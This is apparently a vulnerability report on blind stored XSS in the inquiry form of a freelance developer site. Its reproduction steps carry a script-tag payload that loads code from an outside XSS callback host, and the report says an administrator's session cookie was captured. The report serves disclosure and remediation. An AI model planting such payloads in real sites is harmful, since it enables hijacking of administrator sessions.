## Title
Blind XSS - Freelance Full-Stack Developer
<!-- Write a short, clear title describing the vulnerability and where it was found. Example: Stored XSS in User Profile -->

## Description
**Affected URL:** https://freelance.pwnedbox.site/
<!-- Explain what the vulnerability is, where it exists, and why it is a security issue. Include the affected URL or endpoint. -->
A blind cross-site scripting (XSS) vulnerability exists in the project inquiry form’s **Full Name** and **Message** fields. The submitted payload executes when the inquiry is viewed in the admin panel and sends a callback to the XSS reporting service.
## Steps to Reproduce
<!-- Provide clear, numbered steps so another person can reproduce the issue. Include required requests, parameters, and actions. -->
1. Visit https://freelance.pwnedbox.site/ and navigate to the project inquiry form.
2. Enter the following payload in the **Full Name** and **Message** fields:

   ```html
   '"><script src=https://xss.report/c/satyabratabehera60165></script>
   ```

3. Fill in the remaining required fields and click **Send Project Inquiry**.
4. Open the submitted inquiry in the admin panel.
5. Check the XSS reporting dashboard for a callback from the admin inquiry page.
## POC (Proof of Concept)
<!-- Add screenshots, HTTP requests/responses, payloads, or videos that demonstrate the vulnerability. -->
1. Project inquiry form with payloads in the name and message fields.

<img width="1920" height="969" alt="1" src="https://github.com/user-attachments/assets/03b6ae8e-e270-43a7-b00f-d98826cb0905" />

2. Confirmation that the inquiry was received.

<img width="1920" height="966" alt="2" src="https://github.com/user-attachments/assets/6d91a71f-dd94-463d-a3df-bf4cda2f651b" />

3. Submitted inquiry displayed in the admin panel.

<img width="1920" height="966" alt="3" src="https://github.com/user-attachments/assets/762af3c6-11bb-4b9b-8dc8-938ea9e43ebf" />

4. XSS reporting dashboard showing a callback from the inquiry page.

<img width="1920" height="966" alt="4" src="https://github.com/user-attachments/assets/6be345f2-9ac5-4179-a973-5e39a56c8fa2" />

5. Callback details showing the page URL and captured session cookie.

<img width="1920" height="968" alt="5" src="https://github.com/user-attachments/assets/505ef577-ac29-4d2b-b49c-814d771e572c" />

## Impact
<!-- Explain what an attacker could achieve, who could be affected, and the realistic security consequences. -->
An attacker can submit an inquiry containing JavaScript that executes when an administrator views it. The script can access JavaScript-readable cookies, as demonstrated by the captured session cookie.
## Remediation
<!-- Suggest specific steps to fix the vulnerability. Include secure coding practices or configuration changes where appropriate. -->
1. Apply context-aware output encoding to all inquiry fields displayed in the admin panel.
2. Render user-supplied text as text rather than HTML.
3. Set session cookies with the `HttpOnly`, `Secure`, and appropriate `SameSite` attributes.
4. Implement a restrictive Content Security Policy as an additional layer of protection.
